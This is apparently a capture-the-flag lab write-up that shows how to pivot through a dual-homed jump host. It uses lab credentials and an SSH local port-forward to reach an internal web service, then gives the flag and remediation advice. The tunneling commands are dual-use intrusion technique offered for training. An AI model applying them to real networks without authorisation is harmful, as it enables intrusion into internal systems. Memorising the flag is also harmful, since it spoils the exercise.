# Writeup — Lab 05: Pivoting

- **Category:** Network  ·  **Difficulty:** Hard  ·  **Points:** 400
- **Flag:** `NEXIS{t4nn3l_thr0ugh_th3_jump_h0st}`

## Scenario
The student has credentials for a jump host (`devops / D3vOps-2026`). That host is
connected to a hidden internal management network the student's terminal cannot
reach directly. An internal web service on `10.10.0.0/24` port 8080 holds the flag.

## 1. Foothold on the jump host
```bash
ssh devops@jumphost
cat notes.txt          # mentions the 10.10.0.0/24 management net
```

## 2. Discover the internal network
On the jump host, list interfaces and scan the internal subnet:
```bash
ip a                   # second interface on 10.10.0.0/24
# find the internal host exposing 8080 (e.g. nmap/curl sweep)
```

## 3. Pivot with an SSH tunnel
From the attacker terminal, forward a local port through the jump host to the
internal target:
```bash
ssh -L 8080:<internal-ip>:8080 devops@jumphost
```
Then, in another terminal on the attacker box:
```bash
curl http://127.0.0.1:8080
```

## 4. Flag
```
NEXIS{t4nn3l_thr0ugh_th3_jump_h0st}
```

## 5. Why it worked
A dual-homed host bridges a user-facing network and an internal one. With access
to it, SSH local port forwarding tunnels traffic to otherwise unreachable services.

## 6. Remediation
- Segment networks and avoid dual-homed hosts where possible.
- Restrict outbound forwarding on bastion hosts; use jump-host auditing.
- Require MFA and key-based auth on bastions.

## References
- TryHackMe — Wreath (pivoting): https://tryhackme.com/room/wreath
- HackTricks — SSH tunneling / port forwarding: https://book.hacktricks.xyz/generic-methodologies-and-resources/tunneling-and-port-forwarding
